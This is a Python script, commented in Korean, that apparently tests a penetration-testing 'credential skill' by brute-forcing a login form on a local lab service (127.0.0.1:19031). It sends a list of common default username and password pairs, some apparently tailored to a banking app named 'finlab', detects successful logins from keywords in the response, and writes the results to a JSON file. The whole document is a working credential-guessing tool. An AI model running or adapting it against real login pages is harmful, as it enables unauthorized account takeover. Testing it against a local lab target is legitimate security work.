#!/usr/bin/env python3
"""Enhanced Credential 스킬 테스트 - 내부 컨테이너에서 실행"""
import urllib.request
import urllib.error
import json
from datetime import datetime

target = "http://127.0.0.1:19031/login"
credentials = [
    ("admin", "admin123"), ("admin", "password"),
    ("customer", "customer123"), ("customer", "1234"), ("customer", "123456"),
    ("test", "test123"), ("user", "user123"),
    ("finlab", "finlab123"), ("finlab", "finlab"),
    ("root", "root"), ("guest", "guest"),
    ("bank", "bank123"), ("manager", "manager123"), ("operator", "operator123"),
]

print("="*60)
print("Enhanced Credential 스킬 v5.1 테스트")
print("="*60)
print(f"타겟: {target}")
print(f"Credential: {len(credentials)} 개")
print()

results = []
for user, pwd in credentials:
    # Try form-urlencoded
    try:
        data = f"user={user}&password={pwd}".encode()
        req = urllib.request.Request(target, data=data, method='POST')
        req.add_header('Content-Type', 'application/x-www-form-urlencoded')
        req.add_header('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
        
        with urllib.request.urlopen(req, timeout=5) as resp:
            body = resp.read().decode('utf-8', errors='ignore').lower()
            success = any(x in body for x in ['redirecting', 'dashboard', 'welcome', 'token', 'authenticated'])
            results.append({'user': user, 'pwd': pwd, 'status': resp.status, 'success': success, 'method': 'form'})
            status = "✅" if success else "❌"
            print(f"  {status} {user}:{pwd} - {resp.status} (form)")
    except urllib.error.HTTPError as e:
        body = e.read().decode('utf-8', errors='ignore').lower()
        success = any(x in body for x in ['redirecting', 'dashboard', 'welcome', 'token'])
        results.append({'user': user, 'pwd': pwd, 'status': e.code, 'success': success, 'method': 'form'})
        status = "✅" if success else "❌"
        print(f"  {status} {user}:{pwd} - {e.code} (form)")
    except Exception as e:
        results.append({'user': user, 'pwd': pwd, 'error': str(e), 'success': False, 'method': 'form'})
        print(f"  ❌ {user}:{pwd} - {type(e).__name__}")

successful = [r for r in results if r.get('success')]
print()
print("="*60)
print(f"결과: {len(successful)}/{len(credentials)} 성공")
print("="*60)

output = {
    "method": "Enhanced Credential 스킬 v5.1",
    "target": target,
    "timestamp": datetime.now().isoformat(),
    "total": len(results),
    "successful": len(successful),
    "results": results
}
with open('enhanced_test_output.json', 'w', encoding='utf-8') as f:
    json.dump(output, f, indent=2, ensure_ascii=False)
print(f"저장: enhanced_test_output.json")
